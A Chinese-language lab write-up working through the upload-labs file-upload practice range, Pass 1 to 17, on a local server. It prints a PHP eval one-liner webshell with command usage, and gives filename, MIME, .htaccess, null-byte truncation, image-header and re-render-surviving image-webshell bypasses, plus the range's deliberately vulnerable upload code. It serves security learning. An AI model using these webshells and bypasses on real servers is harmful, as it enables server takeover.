---
title: upload-labs 文件上传靶场
categories:
  - 2026极客
  - Web
tags:
  - 文件上传
  - upload-labs
  - 靶场
description: web 靶场
abbrlink: baaddb3f
date: 2026-12-31 20:50:00
---

<!-- more -->

## 1. 环境与一句话木马

- 靶场：upload-labs，Pass 1–21，本地用 phpstudy 搭 Apache + PHP
- 入口：`http://127.0.0.1/upload-labs-master/`

![upload-labs 环境与 Pass 目录](00-env.png)

### webshell 的概念

- webshell：一串能在服务器上执行系统命令的代码，用来取得服务器控制权
- 一句话木马是最常见的 PHP webshell 形式

### 一句话木马的构造

```php
<?php @eval($_POST['cmd']); ?>
```

- `<?php ... ?>`：PHP 代码标签，服务器识别后把标签内的内容交给 PHP 解析
- `$_POST['cmd']`：以 POST 方式接收名为 `cmd` 的参数，名字可以自定义，`cmd` 是 command 的缩写
- `eval()`：核心函数，把参数字符串当作 PHP 代码执行
- `@`：错误抑制符，执行命令出错时不输出警告和报错，减少暴露
- 用法：上传后访问木马路径，HackBar 勾选 POST，Body 填 `cmd=system('whoami');`

## 2. 前端校验与 MIME

### 前端后缀校验（Pass 1）

- 写完 `shell.php` 后被 Windows 安全中心当成木马直接删掉，先从隔离区恢复或给目录加白名单

![木马被安全中心拦截](pass01-defender-alert.png)

- 直接上传 `.php`，被前端 JS 弹窗拦截

![前端 JS 校验弹窗](pass01-frontend-alert.png)

- 查看源码：只有前端 `checkFile()` 对后缀做校验，后端没有校验

```javascript
function checkFile() {
    var file = document.getElementsByName('upload_file')[0].value;
    if (file == null || file == "") {
        alert("请选择要上传的文件!");
        return false;
    }
    // 定义允许上传的文件类型
    var allow_ext = ".jpg|.png|.gif";
    // 提取上传文件的类型
    var ext_name = file.substring(file.lastIndexOf("."));
    // 判断上传文件类型是否允许上传
    if (allow_ext.indexOf(ext_name + "|") == -1) {
        alert("该文件不允许上传，请上传.jpg|.png|.gif类型的文件,当前文件类型为：" + ext_name);
        return false;
    }
}
```

- 把文件后缀改成 `.jpg` 再上传，前端校验通过

![改后缀后上传](pass01-rename-network.png)

- Burp 抓包，把 `filename="shell.jpg"` 改回 `filename="shell.php"`
- 改包后要看请求 Body：文件内容会丢失，只剩头部和空行，需要手动把 `<?php ... ?>` 加回去

![Burp 抓包中文件内容丢失](pass01-burp-body-empty.png)

- 补回的位置：在文件内容与头部之间空两行，即两个换行回车符之后、下一个 boundary 之前
- 发包后木马写入；用 HackBar 访问 `http://127.0.0.1/upload-labs-master/upload/shell.php`，POST `cmd=system('whoami');` 执行

### MIME 类型校验（Pass 2）

- 后端只检查 `$_FILES['upload_file']['type']`，也就是请求里的 `Content-Type`，由客户端控制
- 直接上传 `shell.php` 时 `Content-Type` 是 `application/octet-stream`，被拦截

![直接上传 php 被 MIME 校验拦截](pass02-mime-blocked.png)

```php
if (($_FILES['upload_file']['type'] == 'image/jpeg') ||
    ($_FILES['upload_file']['type'] == 'image/png') ||
    ($_FILES['upload_file']['type'] == 'image/gif')) {
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $img_path = UPLOAD_PATH . '/' . $_FILES['upload_file']['name'];
    if (move_uploaded_file($temp_file, $img_path)) {
        $is_upload = true;
    }
} else {
    $msg = '文件类型不正确，请重新上传！';
}
```

- Burp 改包：`filename="shell.php"` 不变，把文件 part 的 `Content-Type` 改成 `image/jpeg`

![Burp 修改 Content-Type](pass02-burp-content-type.png)

- 发包后写入成功，HackBar POST `cmd=system('dir');` 执行
- 常见 MIME 类型：

| 文件类型 | MIME 类型（Content-Type） | 常见后缀 |
| --- | --- | --- |
| JPEG 图片 | `image/jpeg` | `.jpg` `.jpeg` |
| PNG 图片 | `image/png` | `.png` |
| GIF 图片 | `image/gif` | `.gif` |
| 纯文本 | `text/plain` | `.txt` |
| HTML 网页 | `text/html` | `.html` |
| PHP 脚本 | `application/x-httpd-php` 或 `application/x-php` | `.php` |
| 普通表单提交 | `application/x-www-form-urlencoded` | 无 |
| 文件上传表单 | `multipart/form-data` | 带 boundary 的长串 |

## 3. 黑名单绕过

### 特殊后缀（Pass 3）

- 黑名单只有 `.asp`、`.aspx`、`.php`、`.jsp` 四种，没覆盖 Apache/PHP 还能解析的其他后缀
- 在 Apache 默认配置下，可被当作 PHP 解析的后缀还有：`phtml`、`php2`、`php4`、`php5`、`pht`、`phar`

```php
$deny_ext = array('.asp', '.aspx', '.php', '.jsp');
$file_name = trim($_FILES['upload_file']['name']);
$file_name = deldot($file_name);
$file_ext = strrchr($file_name, '.');
$file_ext = strtolower($file_ext);
$file_ext = str_replace('.', '', $file_ext);
$file_ext = trim($file_ext);
if (!in_array($file_ext, $deny_ext)) {
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $img_path = UPLOAD_PATH.'/'.date("YmdHis").rand(1000, 9999).'.'.$file_ext;
    if (move_uploaded_file($temp_file, $img_path)) {
        $is_upload = true;
    }
}
```

- 其它几种常见变形：
  - 末尾加空格：`shell.php `，Windows 保存文件时会自动去掉末尾空格，落盘成 `shell.php`
  - 末尾加 `.`：`shell.php.`，同末尾空格，Windows 会自动去掉末尾的点
  - 大小写混合：`shell.PHP`，Linux 下按扩展名直接解析
  - `::$DATA`：`shell.php::$DATA`，Windows 特有的备用数据流写法，落盘时 `::$DATA` 会被去掉
- 上传 `phtml` 木马：保存名由「时间戳 + 四位随机数字」拼成，页面预览图里看不到实际路径
- 到浏览器 Network 的响应包里查看返回内容，找到木马实际写到的位置

![Network 响应中查看保存路径](pass03-network-filename.png)

- 访问返回的文件，命令执行成功
- 环境问题：phpstudy 的 Apache 默认只解析 `.php`，`phtml` 木马访问后不执行；要在 Apache 配置文件的 PHP 解析规则里补上 `phtml` 等后缀

![修改 Apache 解析规则](pass03-apache-config.png)

### .htaccess 与点空格（Pass 4）

- 黑名单补全了常见可解析后缀，但没有补 `.htaccess`
- `.htaccess` 是 Apache 的目录级配置文件：放进某个目录后形成一个局部设置，Apache 处理这个目录及其子目录时按文件里的规则响应
- 关键性质：
  - 无需重启服务，放入即生效
  - 文件名以点开头、没有后缀；在 Linux 下是隐藏文件
- 创建 `.htaccess`，内容是让当前目录下的 `.jpg` 文件按 PHP 代码执行

![.htaccess 内容](pass04-htaccess.png)

```apache
AddType application/x-httpd-php .jpg
```

- 上传 `.htaccess`，再把木马后缀改成 `.jpg` 上传；访问 `shell.jpg` 没有按预期执行

![上传 .htaccess 后访问失败](pass04-htaccess-failed.png)

- 原因：本地 PHP 通过 `mod_fcgid` 运行，Apache 的 `AddType` 在这种模式下不生效
- 换绕过方法，先看源码的过滤流程：

```php
$file_name = trim($_FILES['upload_file']['name']);          // 去首尾空格
$file_name = deldot($file_name);                            // 从右往左去掉末尾的点，直到不是点
$file_ext = strrchr($file_name, '.');                       // 从右往左找第一个点，截取后面作为后缀
$file_ext = strtolower($file_ext);                          // 转小写
$file_ext = str_ireplace('::$DATA', '', $file_ext);         // 去掉 ::$DATA
$file_ext = trim($file_ext);                                // 再去空格
if (!in_array($file_ext, $deny_ext)) {
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $img_path = UPLOAD_PATH.'/'.$file_name;
    if (move_uploaded_file($temp_file, $img_path)) {
        $is_upload = true;
    }
}
```

- 检测只做一次，和 SQL 注入里的双写/复写绕过同理
- 目标是让服务器最终解析到 `.php`，把 `.php` 用「替死鬼」包起来，构造 `.php. .`
- 过滤过程：`deldot` 去掉最后一个点得 `shell.php. `；`strrchr` 取到 `. `；`trim` 后是 `.`，不在黑名单
- Windows 不允许文件名以点或空格结尾，落盘时自动去掉 `. `，最终变成 `shell.php`
- 想直接重命名或用终端命令改名，都会被 Windows 自动改回去

![Windows 下重命名被改回](pass04-rename-failed.png)

- 用 Burp 拦截 POST 包，把 `filename` 改成 `shell.php. .`

![Burp 改 filename 为 shell.php. .](pass04-burp-filename.png)

- 木马写入成功，但访问是空白页，执行不了命令

![写入后访问为空白](pass04-empty-response.png)

![HackBar 发 POST 仍为空白](pass04-hackbar-empty.png)

- 原因是在浏览器 Network 里用 Copy as fetch 改包一直丢文件内容：fetch 按文本处理，文件是二进制，转换时内容被丢掉；改包还是用 Burp
- 改用 Burp 后命令执行成功

### 点空格（Pass 5）

- 黑名单增加了 `.htaccess`
- Pass 4 已经用点空格绕过，这关同理，`shell.php. .` 用 Burp 改包直接通过

### 大小写绕过（Pass 6）

- 源码：

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])) {
    if (file_exists(UPLOAD_PATH)) {
        $deny_ext = array(".php",".php5",".php4",".php3",".php2",".html",".htm",".phtml",".pht",".pHp",".pHp5",".pHp4",".pHp3",".pHp2",".Html",".Htm",".pHtml",".jsp",".jspa",".jspx",".jsw",".jsv",".jspf",".jtml",".jSp",".jSpx",".jSpa",".jSw",".jSv",".jSpf",".jHtml",".asp",".aspx",".asa",".asax",".ascx",".ashx",".asmx",".cer",".aSp",".aSpx",".aSa",".aSax",".aScx",".aShx",".aSmx",".cEr",".sWf",".swf",".htaccess",".ini");
        $file_name = trim($_FILES['upload_file']['name']);
        $file_name = deldot($file_name);//删除文件名末尾的点
        $file_ext = strrchr($file_name, '.');
        $file_ext = str_ireplace('::$DATA', '', $file_ext);//去除字符串::$DATA
        $file_ext = trim($file_ext); //首尾去空

        if (!in_array($file_ext, $deny_ext)) {
            $temp_file = $_FILES['upload_file']['tmp_name'];
            $img_path = UPLOAD_PATH.'/'.date("YmdHis").rand(1000,9999).$file_ext;
            if (move_uploaded_file($temp_file, $img_path)) {
                $is_upload = true;
            } else {
                $msg = '上传出错！';
            }
        } else {
            $msg = '此文件类型不允许上传！';
        }
    } else {
        $msg = UPLOAD_PATH . '文件夹不存在,请手工创建！';
    }
}
```

- 保存名被强制改成「时间戳 + 随机数 + 后缀」，原本拿 `.php` 当文件末尾后缀的点包裹法失效
- 但源码删掉了 `strtolower()`；黑名单里虽然列了 `.pHp` 等部分混合大小写，但没有列全，用黑名单中没有的写法（如 `.PHP`）绕过

- 上传成功，但文件被重命名，需要到 Network 响应里找新文件名

![Network 响应里找到重命名后的文件](pass06-network-filename.png)

- 第一次访问返回 500

![访问返回 500](pass06-500-error.png)

- 原因是本地 Apache 对大小写后缀的 PHP 解析写死了，识别失败报 500；换 Nginx 对大小写更宽容，访问后执行成功

### 末尾空格（Pass 7）

- 源码：

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])) {
    if (file_exists(UPLOAD_PATH)) {
        $deny_ext = array(".php",".php5",".php4",".php3",".php2",".html",".htm",".phtml",".pht",".pHp",".pHp5",".pHp4",".pHp3",".pHp2",".Html",".Htm",".pHtml",".jsp",".jspa",".jspx",".jsw",".jsv",".jspf",".jtml",".jSp",".jSpx",".jSpa",".jSw",".jSv",".jSpf",".jHtml",".asp",".aspx",".asa",".asax",".ascx",".ashx",".asmx",".cer",".aSp",".aSpx",".aSa",".aSax",".aScx",".aShx",".aSmx",".cEr",".sWf",".swf",".htaccess",".ini");
        $file_name = $_FILES['upload_file']['name'];
        $file_name = deldot($file_name);//删除文件名末尾的点
        $file_ext = strrchr($file_name, '.');
        $file_ext = strtolower($file_ext); //转换为小写
        $file_ext = str_ireplace('::$DATA', '', $file_ext);//去除字符串::$DATA
        
        if (!in_array($file_ext, $deny_ext)) {
            $temp_file = $_FILES['upload_file']['tmp_name'];
            $img_path = UPLOAD_PATH.'/'.date("YmdHis").rand(1000,9999).$file_ext;
            if (move_uploaded_file($temp_file,$img_path)) {
                $is_upload = true;
            } else {
                $msg = '上传出错！';
            }
        } else {
            $msg = '此文件不允许上传';
        }
    } else {
        $msg = UPLOAD_PATH . '文件夹不存在,请手工创建！';
    }
}
```

- 少了 `trim()`，后缀取到的是带末尾空格的 `.php `，不在黑名单
- Burp 改包，把 `filename` 改成 `shell.php `，末尾加一个空格

![Burp 在 filename 末尾加空格](pass07-burp-space.png)

- Windows 保存时去掉末尾空格，落盘成 `shell.php`，访问执行成功

### 末尾点（Pass 8）

- 源码：

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])) {
    if (file_exists(UPLOAD_PATH)) {
        $deny_ext = array(".php",".php5",".php4",".php3",".php2",".html",".htm",".phtml",".pht",".pHp",".pHp5",".pHp4",".pHp3",".pHp2",".Html",".Htm",".pHtml",".jsp",".jspa",".jspx",".jsw",".jsv",".jspf",".jtml",".jSp",".jSpx",".jSpa",".jSw",".jSv",".jSpf",".jHtml",".asp",".aspx",".asa",".asax",".ascx",".ashx",".asmx",".cer",".aSp",".aSpx",".aSa",".aSax",".aScx",".aShx",".aSmx",".cEr",".sWf",".swf",".htaccess",".ini");
        $file_name = trim($_FILES['upload_file']['name']);
        $file_ext = strrchr($file_name, '.');
        $file_ext = strtolower($file_ext); //转换为小写
        $file_ext = str_ireplace('::$DATA', '', $file_ext);//去除字符串::$DATA
        $file_ext = trim($file_ext); //首尾去空
        
        if (!in_array($file_ext, $deny_ext)) {
            $temp_file = $_FILES['upload_file']['tmp_name'];
            $img_path = UPLOAD_PATH.'/'.$file_name;
            if (move_uploaded_file($temp_file, $img_path)) {
                $is_upload = true;
            } else {
                $msg = '上传出错！';
            }
        } else {
            $msg = '此文件类型不允许上传！';
        }
    } else {
        $msg = UPLOAD_PATH . '文件夹不存在,请手工创建！';
    }
}
```

- 没有 `deldot()` 去除末尾的点，`strrchr($file_name, '.')` 对 `shell.php.` 取到最后一个点，后缀是 `.`，不在黑名单
- Burp 改包，`filename` 改成 `shell.php.`

![Burp 在 filename 末尾加点](pass08-burp-dot.png)

- Windows 保存时去掉末尾的点，落盘成 `shell.php`，访问执行成功

### NTFS 备用数据流（Pass 9）

- 源码：

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])) {
    if (file_exists(UPLOAD_PATH)) {
        $deny_ext = array(".php",".php5",".php4",".php3",".php2",".html",".htm",".phtml",".pht",".pHp",".pHp5",".pHp4",".pHp3",".pHp2",".Html",".Htm",".pHtml",".jsp",".jspa",".jspx",".jsw",".jsv",".jspf",".jtml",".jSp",".jSpx",".jSpa",".jSw",".jSv",".jSpf",".jHtml",".asp",".aspx",".asa",".asax",".ascx",".ashx",".asmx",".cer",".aSp",".aSpx",".aSa",".aSax",".aScx",".aShx",".aSmx",".cEr",".sWf",".swf",".htaccess",".ini");
        $file_name = trim($_FILES['upload_file']['name']);
        $file_name = deldot($file_name);//删除文件名末尾的点
        $file_ext = strrchr($file_name, '.');
        $file_ext = strtolower($file_ext); //转换为小写
        $file_ext = trim($file_ext); //首尾去空
        
        if (!in_array($file_ext, $deny_ext)) {
            $temp_file = $_FILES['upload_file']['tmp_name'];
            $img_path = UPLOAD_PATH.'/'.date("YmdHis").rand(1000,9999).$file_ext;
            if (move_uploaded_file($temp_file, $img_path)) {
                $is_upload = true;
            } else {
                $msg = '上传出错！';
            }
        } else {
            $msg = '此文件类型不允许上传！';
        }
    } else {
        $msg = UPLOAD_PATH . '文件夹不存在,请手工创建！';
    }
}
```

- 没有 `str_ireplace('::$DATA', '', $file_ext)`，`shell.php::$DATA` 的后缀是 `.php::$DATA`，不在黑名单
- 备用数据流（ADS）：
  - 一个文件可以存放多组数据，每组是一个数据流
  - 主数据流是打开文件默认看到的内容；额外数据流是附加在文件上的隐藏数据流
  - 形式如 `文件名:流名:$DATA`，冒号前为空表示使用文件的默认数据流
  - Windows 特有，系统把 `::$DATA` 识别为数据流标记，保存到磁盘时自动删去
- Windows 文件重命名不允许包含冒号，只能用 Burp 抓包改

![Burp 改 filename 为 shell.php::$DATA](pass09-burp-ads.png)

- 落盘后变成 `shell.php`，访问执行成功

### 点空格组合（Pass 10）

- 源码：

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])) {
    if (file_exists(UPLOAD_PATH)) {
        $deny_ext = array(".php",".php5",".php4",".php3",".php2",".html",".htm",".phtml",".pht",".pHp",".pHp5",".pHp4",".pHp3",".pHp2",".Html",".Htm",".pHtml",".jsp",".jspa",".jspx",".jsw",".jsv",".jspf",".jtml",".jSp",".jSpx",".jSpa",".jSw",".jSv",".jSpf",".jHtml",".asp",".aspx",".asa",".asax",".ascx",".ashx",".asmx",".cer",".aSp",".aSpx",".aSa",".aSax",".aScx",".aShx",".aSmx",".cEr",".sWf",".swf",".htaccess",".ini");
        $file_name = trim($_FILES['upload_file']['name']);
        $file_name = deldot($file_name);//删除文件名末尾的点
        $file_ext = strrchr($file_name, '.');
        $file_ext = strtolower($file_ext); //转换为小写
        $file_ext = str_ireplace('::$DATA', '', $file_ext);//去除字符串::$DATA
        $file_ext = trim($file_ext); //首尾去空
        
        if (!in_array($file_ext, $deny_ext)) {
            $temp_file = $_FILES['upload_file']['tmp_name'];
            $img_path = UPLOAD_PATH.'/'.$file_name;
            if (move_uploaded_file($temp_file, $img_path)) {
                $is_upload = true;
            } else {
                $msg = '上传出错！';
            }
        } else {
            $msg = '此文件类型不允许上传！';
        }
    } else {
        $msg = UPLOAD_PATH . '文件夹不存在,请手工创建！';
    }
}
```

- 过滤逻辑与 Pass 4 基本一致，同样只检测一次
- 两种方法都可行：上传 `.htaccess`，或者用点空格 `shell.php. .`
- 这里用 Burp 改包为 `shell.php. .`，落盘后执行成功

### 双写绕过（Pass 11）

- 源码：

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])) {
    if (file_exists(UPLOAD_PATH)) {
        $deny_ext = array("php","php5","php4","php3","php2","html","htm","phtml","pht","jsp","jspa","jspx","jsw","jsv","jspf","jtml","asp","aspx","asa","asax","ascx","ashx","asmx","cer","swf","htaccess","ini");

        $file_name = trim($_FILES['upload_file']['name']);
        $file_name = str_ireplace($deny_ext,"", $file_name);
        $temp_file = $_FILES['upload_file']['tmp_name'];
        $img_path = UPLOAD_PATH.'/'.$file_name;        
        if (move_uploaded_file($temp_file, $img_path)) {
            $is_upload = true;
        } else {
            $msg = '上传出错！';
        }
    } else {
        $msg = UPLOAD_PATH . '文件夹不存在,请手工创建！';
    }
}
```

- 文件名转小写后，用 `str_ireplace($deny_ext, "", $file_name)` 把黑名单里的后缀词从文件名中删除
- `str_ireplace` 不区分大小写，但只替换一轮、不递归检查
- 传 `shell.pphphp`：第一次匹配删掉中间的 `php`，得到 `shell.php`，放行并落盘

- 上传后访问 `shell.php`，命令执行成功

## 4. 白名单与路径截断

### GET 00 截断（Pass 12）

- 源码：

```php
$is_upload = false;
$msg = null;
if(isset($_POST['submit'])){
    $ext_arr = array('jpg','png','gif');
    $file_ext = substr($_FILES['upload_file']['name'],strrpos($_FILES['upload_file']['name'],".")+1);
    if(in_array($file_ext,$ext_arr)){
        $temp_file = $_FILES['upload_file']['tmp_name'];
        $img_path = $_GET['save_path']."/".rand(10, 99).date("YmdHis").".".$file_ext;

        if(move_uploaded_file($temp_file,$img_path)){
            $is_upload = true;
        } else {
            $msg = '上传出错！';
        }
    } else{
        $msg = "只允许上传.jpg|.png|.gif类型文件！";
    }
}
```

- 使用白名单，只允许 `jpg/png/gif`，改后缀行不通；但这关的保存路径 `save_path` 来自 GET，可控

- 最终保存路径 = 传入的 `save_path` + `/` + 随机名 + 后缀
- 00 截断（空字节截断）：`\0` 经 URL 编码是 `%00`，代表字符串结束标记
- `move_uploaded_file` 读到 `\0` 就认为文件名结束，后面的随机名字和 `.jpg` 被截断
- 只在 PHP < 5.3.4 生效；本地 PHP 版本太高，切换低版本 PHP 测试

![phpstudy 切换 PHP 版本](pass12-php-version.png)

- Burp 抓包修改请求，让 `save_path=../upload/shell.php%00`

![Burp 修改 GET 的 save_path](pass12-burp-save-path.png)

- 上传文件本身用 `.jpg` 通过白名单；路径在 `%00` 处截断，最终写入 `shell.php`，访问执行成功

### POST 00 截断（Pass 13）

- 源码：

```php
$is_upload = false;
$msg = null;
if(isset($_POST['submit'])){
    $ext_arr = array('jpg','png','gif');
    $file_ext = substr($_FILES['upload_file']['name'],strrpos($_FILES['upload_file']['name'],".")+1);
    if(in_array($file_ext,$ext_arr)){
        $temp_file = $_FILES['upload_file']['tmp_name'];
        $img_path = $_POST['save_path']."/".rand(10, 99).date("YmdHis").".".$file_ext;

        if(move_uploaded_file($temp_file,$img_path)){
            $is_upload = true;
        } else {
            $msg = "上传失败";
        }
    } else {
        $msg = "只允许上传.jpg|.png|.gif类型文件！";
    }
}
```

- 与 Pass 12 相同，只是可控的 `save_path` 从 GET 变成 POST
- GET 与 POST 的区别：GET 里写 `%00` 会被浏览器自动解码成空字节 `0x00`；POST 的 `multipart/form-data` 字段不会自动解码，`%00` 只是三个普通字符
- 所以要在 Burp 里把默认的 raw（原始文本）视图切换成 Hex 视图，直接插入字节 `00`
- 先抓包，把路径改成 `shell.php`

![Burp 把 POST save_path 改为 shell.php](pass13-burp-save-path.png)

- 切到 Hex 视图，在 `shell.php` 最后一个 `p` 后面右键 Insert byte，输入 `00`

![Hex 视图插入 00 字节](pass13-burp-hex-insert.png)

- 插入后可以看到 `php` 后面多出一个 `00` 空字符

![Hex 视图多出 00 字节](pass13-burp-hex-result.png)

- 发包后路径在 `\0` 处截断，写入 `shell.php`，访问执行成功

## 5. 文件头与图片检测

### 文件头检测（Pass 14）

- 源码：

```php
function getReailFileType($filename){
    $file = fopen($filename, "rb");
    $bin = fread($file, 2); //只读2字节
    fclose($file);
    $strInfo = @unpack("C2chars", $bin);    
    $typeCode = intval($strInfo['chars1'].$strInfo['chars2']);    
    $fileType = '';    
    switch($typeCode){      
        case 255216:            
            $fileType = 'jpg';
            break;
        case 13780:            
            $fileType = 'png';
            break;        
        case 7173:            
            $fileType = 'gif';
            break;
        default:            
            $fileType = 'unknown';
        }    
        return $fileType;
}

$is_upload = false;
$msg = null;
if(isset($_POST['submit'])){
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $file_type = getReailFileType($temp_file);

    if($file_type == 'unknown'){
        $msg = "文件未知，上传失败！";
    }else{
        $img_path = UPLOAD_PATH."/".rand(10, 99).date("YmdHis").".".$file_type;
        if(move_uploaded_file($temp_file,$img_path)){
            $is_upload = true;
        } else {
            $msg = "上传出错！";
        }
    }
}
```

- 每种文件有特定的开头字节；这个函数只检查文件头部，不检查后续内容
- 构造图片马：
  - 图片格式有开头和结束标志；在结束标志后塞入木马，不影响图片正常显示
  - 图片解析器读到结束标志停止，PHP 引擎会全文扫描并执行代码
  - 手动：`FF D8 [图片数据...] FF D9 <?php @eval($_POST['1']); ?>`
  - 自动：`copy /b cat.jpg + shell.php shell.jpg`，终端里把图片以二进制、木马以文本拼接
- 配合文件包含漏洞执行：
  - PHP 的 `include` 会把文件内容当作代码执行
  - 直接访问图片马只会交给 Apache 当图片输出，需要找到文件包含点把图片马交给 PHP 引擎
  - 试过用 `.htaccess` 加载图片马，但这一关同样检查 `.htaccess` 的文件头，传不上去
- 另一种更简单的绕过：手动写前两个字节，保存为 `shell.jpg` 上传

![手写 GIF89a 文件头加一句话](pass14-fake-header-txt.png)

- 实操：
  - 准备一张图片，在终端用 `copy /b` 拼接

![cmd 中 copy /b 拼接](pass14-copy-b.png)

  - 上传后通过 `include.php?file=upload/...` 文件包含执行

![include.php 文件包含执行图片马](pass14-include.png)

- 踩坑 1：上传的图片马被识别成 png，服务器把后缀强行改成了 `.png`，拼接时开头字符变成了 PNG 的

![图片被识别为 png 并改名](pass14-renamed-png.png)

- 访问写入的图片马，图片能显示但尾部没有木马；用记事本打开 `shell.jpg` 查看内容

![记事本打开 shell.jpg](pass14-notepad.jpg.png)

- 发现木马被破坏了，结构不完整导致不能执行

![尾部木马结构不完整](pass14-broken-code.png)

- 手动补齐木马后执行成功
- 教训：拼接完成后先在记事本里打开确认木马完整，再上传

### getimagesize（Pass 15）

- 源码：

```php
function isImage($filename){
    $types = '.jpeg|.png|.gif';
    if(file_exists($filename)){
        $info = getimagesize($filename);
        $ext = image_type_to_extension($info[2]);
        if(stripos($types,$ext)>=0){
            return $ext;
        }else{
            return false;
        }
    }else{
        return false;
    }
}

$is_upload = false;
$msg = null;
if(isset($_POST['submit'])){
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $res = isImage($temp_file);
    if(!$res){
        $msg = "文件未知，上传失败！";
    }else{
        $img_path = UPLOAD_PATH."/".rand(10, 99).date("YmdHis").$res;
        if(move_uploaded_file($temp_file,$img_path)){
            $is_upload = true;
        } else {
            $msg = "上传出错！";
        }
    }
}
```

- 新函数 `getimagesize()`：Pass 14 只查文件头，伪造前两字节就能通过；这关检查整个文件，必须是真实图片才能通过
- 用上一关构造好的真实图片马直接上传成功，再通过文件包含执行

### exif_imagetype（Pass 16）

- 源码：

```php
function isImage($filename){
    //需要开启php_exif模块
    $image_type = exif_imagetype($filename);
    switch ($image_type) {
        case IMAGETYPE_GIF:
            return "gif";
            break;
        case IMAGETYPE_JPEG:
            return "jpg";
            break;
        case IMAGETYPE_PNG:
            return "png";
            break;    
        default:
            return false;
            break;
    }
}

$is_upload = false;
$msg = null;
if(isset($_POST['submit'])){
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $res = isImage($temp_file);
    if(!$res){
        $msg = "文件未知，上传失败！";
    }else{
        $img_path = UPLOAD_PATH."/".rand(10, 99).date("YmdHis").".".$res;
        if(move_uploaded_file($temp_file,$img_path)){
            $is_upload = true;
        } else {
            $msg = "上传出错！";
        }
    }
}
```

- `exif_imagetype()` 依据不同文件格式读取不同字节长度，比 `getimagesize()` 更轻量快速
- 仍然可以手动伪造对应格式的文件头绕过，也可以用真实图片马
- 函数依赖 exif 扩展；本地原环境未启用，切换到 PHP 5.6.9 并开启 exif 后测试
- 换上真实图片马，上传成功，再通过文件包含执行
- 这几关就是多认识几个文件检测函数，把字典加厚

### 二次渲染（Pass 17）

- 源码：

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])){
    // 获得上传文件的基本信息，文件名，类型，大小，临时文件路径
    $filename = $_FILES['upload_file']['name'];
    $filetype = $_FILES['upload_file']['type'];
    $tmpname = $_FILES['upload_file']['tmp_name'];

    $target_path=UPLOAD_PATH.'/'.basename($filename);

    // 获得上传文件的扩展名
    $fileext= substr(strrchr($filename,"."),1);

    //判断文件后缀与类型，合法才进行上传操作
    if(($fileext == "jpg") && ($filetype=="image/jpeg")){
        if(move_uploaded_file($tmpname,$target_path)){
            //使用上传的图片生成新的图片
            $im = imagecreatefromjpeg($target_path);

            if($im == false){
                $msg = "该文件不是jpg格式的图片！";
                @unlink($target_path);
            }else{
                //给新图片指定文件名
                srand(time());
                $newfilename = strval(rand()).".jpg";
                //显示二次渲染后的图片（使用用户上传图片生成的新图片）
                $img_path = UPLOAD_PATH.'/'.$newfilename;
                imagejpeg($im,$img_path);
                @unlink($target_path);
                $is_upload = true;
            }
        } else {
            $msg = "上传出错！";
        }

    }else if(($fileext == "png") && ($filetype=="image/png")){
        if(move_uploaded_file($tmpname,$target_path)){
            //使用上传的图片生成新的图片
            $im = imagecreatefrompng($target_path);

            if($im == false){
                $msg = "该文件不是png格式的图片！";
                @unlink($target_path);
            }else{
                 //给新图片指定文件名
                srand(time());
                $newfilename = strval(rand()).".png";
                //显示二次渲染后的图片（使用用户上传图片生成的新图片）
                $img_path = UPLOAD_PATH.'/'.$newfilename;
                imagepng($im,$img_path);

                @unlink($target_path);
                $is_upload = true;               
            }
        } else {
            $msg = "上传出错！";
        }

    }else if(($fileext == "gif") && ($filetype=="image/gif")){
        if(move_uploaded_file($tmpname,$target_path)){
            //使用上传的图片生成新的图片
            $im = imagecreatefromgif($target_path);
            if($im == false){
                $msg = "该文件不是gif格式的图片！";
                @unlink($target_path);
            }else{
                //给新图片指定文件名
                srand(time());
                $newfilename = strval(rand()).".gif";
                //显示二次渲染后的图片（使用用户上传图片生成的新图片）
                $img_path = UPLOAD_PATH.'/'.$newfilename;
                imagegif($im,$img_path);

                @unlink($target_path);
                $is_upload = true;
            }
        } else {
            $msg = "上传出错！";
        }
    }else{
        $msg = "只允许上传后缀为.jpg|.png|.gif的图片文件！";
    }
}
```

- 分两步：先要求后缀与 MIME 一致（`jpg` 对 `image/jpeg`、`png` 对 `image/png`、`gif` 对 `image/gif`），再对图片做二次渲染
- `imagecreatefromjpeg/png/gif` 把上传的图片强行读取并重新提取像素数据，之前在图片尾部塞木马的办法失效，会被直接丢弃
- 不是所有区域都会被重新编码，需要找到重渲染后不会被破坏的特征块，把木马插进去
- GIF：
  - 用 HxD 制作一个极小的 1×1 GIF

![HxD 打开极小 GIF](pass17-hxd-mini-gif.png)

  - 上传后下载二次渲染后的 GIF

![下载二次渲染后的 GIF](pass17-rendered-gif.png)

  - 用 HxD 打开原 GIF 和渲染后的 GIF 比较，标红的是变动字节；这个极小 GIF 完全一致

![HxD 比较两个 GIF](pass17-hxd-compare.png)

  - 1×1 极简 GIF 全部字节不变是特殊巧合；GD 库的规则是只有全局颜色表属于图片规范里允许存在 RGB 数据的合法位置，往别的位置乱改会破坏 GIF 结构，GD 识别失败
  - 写 Python 脚本把一句话木马转成带空格的十六进制，方便插入

```python
payload = '<?php @eval($_POST["q"]); ?>'
hex_str = payload.encode('utf-8').hex()
hex_with_space = ' '.join([hex_str[i:i+2] for i in range(0, len(hex_str), 2)])
print(hex_with_space)
```

  - 这个 GIF 颜色表太小，塞不下转换后的木马，需要换大一些的图片
  - GIF 全局颜色表字节总数必须是 3 的倍数（每三个字节一组 RGB），不足必须填充，否则解析出错
  - 换大图后把木马十六进制插入颜色表

![在 GIF 颜色表中插入十六进制木马](pass17-hxd-color-table.png)

  - 上传后用文件包含执行
- JPG：
  - 在未被重新编码改变的区域原地覆盖写入
  - 不增加、不删除字节，保持文件总长度不变，没有字节倍数要求
- PNG：
  - 分块存储，每个块带 CRC 校验
  - 最大限制不是字节倍数而是 CRC：改了块内数据后 CRC 对不上，解析器直接丢弃这个块，payload 消失
  - 需要同步重算 CRC
- 上传后用文件包含执行

## 6. 条件竞争与重命名

### 条件竞争（Pass 18）

